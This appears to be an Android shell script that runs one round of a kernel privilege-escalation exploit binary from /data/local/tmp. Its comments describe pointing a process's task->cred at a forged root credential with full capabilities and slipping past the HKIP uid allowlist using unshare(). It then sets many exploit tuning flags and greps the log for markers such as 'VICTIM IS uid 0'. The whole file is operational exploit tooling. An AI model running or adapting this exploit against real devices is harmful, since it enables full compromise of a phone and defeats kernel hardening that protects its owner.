#!/system/bin/sh
# Round 100: point task->cred at the payload-page cred copy (uid 0, gid 2000,
# full caps, security/user_ns/group_info refs from the profile), with the HKIP
# uid allowlist bit lit by unshare().  GLK_CRED_PAGE_OFF makes the written value
# payload_base + 0x1080, resolved inside the route after the page is built.
BIN=/data/local/tmp/glkMQ
LOG=/data/local/tmp/l5_r103.log
export GLK_L5=1
export GLK_HKIP_UNSHARE=1
export GLK_FAKE_GID=2000
export GLK_CRED_PAGE_OFF=1080
export GLK_SIGKICK=1
export GLK_SIGGUARD=1
export GLK_NO_PUNCH=1
export GLK_SHIFT=4
export GLK_CLEAN=1
export GLK_OWNER_ZERO=1
export GLK_RELEASE_PIPE=1
export GLK_FAKE_TOP=1
export GLK_ONE_CALL=1
export GLK_NO_FALLBACK=1
export GLK_TASK_OWNER=1
export GLK_ONE_SHOT=1
export GLK_ARM_CHILD=1
export GLK_LOCK_ZEROSLOT=1
export GLK_TIF_FIX=1
export GLK_SLOT_FILE=/data/local/tmp/gl.slot
cd /data/local/tmp
timeout 600 $BIN --load-prebuilt-profile ./profile.bin > $LOG 2>&1
sync
echo "=== round100 verdicts ==="
grep -a "cred copy" $LOG | tail -2
grep -a "L5 unshare:" $LOG
grep -a "child uid" $LOG
grep -a "VICTIM IS uid 0" $LOG